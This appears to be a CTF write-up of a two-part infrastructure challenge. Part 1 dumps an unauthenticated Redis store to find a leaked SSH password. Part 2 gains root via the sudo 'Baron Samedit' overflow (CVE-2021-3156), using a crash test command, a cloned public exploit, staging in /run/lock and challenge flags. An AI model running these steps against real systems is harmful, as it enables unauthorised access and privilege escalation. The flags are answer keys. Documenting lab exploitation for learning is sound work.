---
id: "EX-B8EA90"
title: "Infrastructure 3 · Redis and host privilege"
date: "2026-10-10"
event: "KPMG CTF '26"
ctf: "KPMG CTF '26"
category: infra
field: infra
summary: "A Redis exposure and an unpatched privilege boundary illustrated two independent failures on the same host."
tags: ["redis","ssh","patch-management"]
status: ended
draft: false
challengeNumber: 3
---


![Pasted image 20261010143734](/experiments/vault-kpmg-infra-3/Pasted%20image%2020261010143734.png)

```
PING → PONG
db0:keys=41,expires=8
```

That's promising because the challenge explicitly mentions secrets stored in an in-memory key-value store.


Username

`maya.chen`

Password

`Onboard-Maya25!`


KPMG_CTF{ogHj5_Pbx2wk0LkunW-zGX6sTa-pX_Dq_h36Ks8Mz9I}


---

![Pasted image 20261010151339](/experiments/vault-kpmg-infra-3/Pasted%20image%2020261010151339.png)


Part 1 was to recover a user flag from a legacy Acme system. Part 2 required escalating from that user to root.

## Part 1 — Redis leak to SSH access

### Reconnaissance

The website showed an Acme Operations login page. Two other challenge ports were provided, so I checked their service banners using `nc`:

```
nc 0.cloud.chals.io 15518
nc 0.cloud.chals.io 18714
```

Port `15518` returned an OpenSSH banner. Port `18714` returned Redis-style `-ERR unknown command` responses. Since the description mentioned an in-memory key-value store, Redis was the first place to investigate.

I connected with:

```
redis-cli -h 0.cloud.chals.io -p 18714
PING
INFO keyspace
SCAN 0 COUNT 100
```

`PING` returned `PONG`, confirming unauthenticated access. `INFO keyspace` showed 41 keys in `db0`. `SCAN` returned all 41 keys with cursor `0`, including employee, account, session, and private-message records.

![Pasted image 20261010155908](/experiments/vault-kpmg-infra-3/Pasted%20image%2020261010155908.png)
### Finding the leaked password

The account-cache keys contained bank details, not passwords. The private message threads were a better lead because credentials might have been shared during onboarding.

```
GET message:thread:dm-baron-maya
```

In a message dated June 3, Baron Samedit gave Maya Chen a temporary SSH credential for staging/maintenance servers:

```
Username: maya.chen
Password: Onboard-Maya25!
```

Maya replied that she had tested it successfully. This linked the Redis disclosure to the SSH service.

![Pasted image 20261010145020](/experiments/vault-kpmg-infra-3/Pasted%20image%2020261010145020.png)

### SSH access and user flag

```
ssh -p 15518 maya.chen@0.cloud.chals.io
whoami
find /home/maya.chen -type f
cat /home/maya.chen/.local/share/acme-agent/.vault/user.txt
```

SSH login worked with the leaked password. Searching Maya's home directory revealed a hidden `.vault/user.txt` file under the Acme agent data directory.

**Part 1 flag:**

```
KPMG_CTF{ogHj5_Pbx2wk0LkunW-zGX6sTa-pX_Dq_h36Ks8Mz9I}
```

![Pasted image 20261010150730](/experiments/vault-kpmg-infra-3/Pasted%20image%2020261010150730.png)


## Part 2 — Baron Samedit privilege escalation

### Enumeration

Part 2 exposed a separate SSH port. I reused Maya's credential:

```
ssh -p 15139 maya.chen@0.cloud.chals.io
id
sudo -l
find / -type f -perm -4000 2>/dev/null
sudo --version | head -n 1
dpkg -l sudo
```

Maya had no sudo privileges, but `/usr/bin/sudo` was setuid-root. The installed package was `sudo 1.8.31-1ubuntu1`. The name **Baron Samedit** from Part 1 pointed to **CVE-2021-3156**, a heap-based buffer overflow in `sudo` that can allow local privilege escalation.

I confirmed the heap-corruption behavior with:

```
sudoedit -s '\' "$(python3 -c 'print("A"*65536)')"
```

It returned `malloc(): corrupted top size` and aborted. That supported the vulnerability hypothesis, although the crash alone did not give root access.

### Finding a place to stage the exploit

The target had no `gcc`, `make`, or `git`, so I had to compile locally in WSL. WSL used glibc 2.39 while the target used glibc 2.31, so I built the main executable statically for compatibility.

The target also restricted writes to `/tmp`, `/var/tmp`, and `/dev/shm`. A root-run script, `/usr/local/bin/acme-fs-guard.sh`, removed newly created files from Maya's home directory every few seconds. I checked writable directories with:

```
find / -xdev -type d -writable 2>/dev/null | head -60
ls -ld /run/lock
findmnt -T /run/lock -o TARGET,OPTIONS
```

`/run/lock` was writable and its mount did not show `noexec`, so I used it to hold the exploit files.

![Pasted image 20261010160037](/experiments/vault-kpmg-infra-3/Pasted%20image%2020261010160037.png)

### Exploit and root flag

The first Baron Samedit PoC (`blasty/CVE-2021-3156`) executed but did not produce a root shell. I switched to the `Whiteh4tWolf/Sudo-1.8.31-Root-Exploit` PoC and compiled it on WSL:

```
git clone https://github.com/Whiteh4tWolf/Sudo-1.8.31-Root-Exploit.git
cd Sudo-1.8.31-Root-Exploit
make
gcc -static -O3 -o exploit exploit.c
```

I transferred the executable and its `libnss_x` payload directory to the writable location using SCP:

```
scp -P 15139 -r exploit libnss_x maya.chen@0.cloud.chals.io:/run/lock/
```

![Pasted image 20261010160636](/experiments/vault-kpmg-infra-3/Pasted%20image%2020261010160636.png)

Then, in the SSH session:

```
cd /run/lock
./exploit
whoami
id
cat /root/root.txt
```

The exploit opened a root shell. `whoami` returned `root`, and `id` confirmed `uid=0(root)`.

**Part 2 flag:**

```
KPMG_CTF{aLrYDaLSm8PxhrQ9oP6u6oVIfAufUbiQX2dnLDA8BOw}
```

![Pasted image 20261010160651](/experiments/vault-kpmg-infra-3/Pasted%20image%2020261010160651.png)

## Conclusion

Part 1 was an **information-disclosure issue**: unauthenticated Redis access exposed a temporary SSH password in a private message. Part 2 was **local privilege escalation**: a vulnerable setuid `sudo` binary allowed Maya's low-privileged SSH account to obtain root through CVE-2021-3156.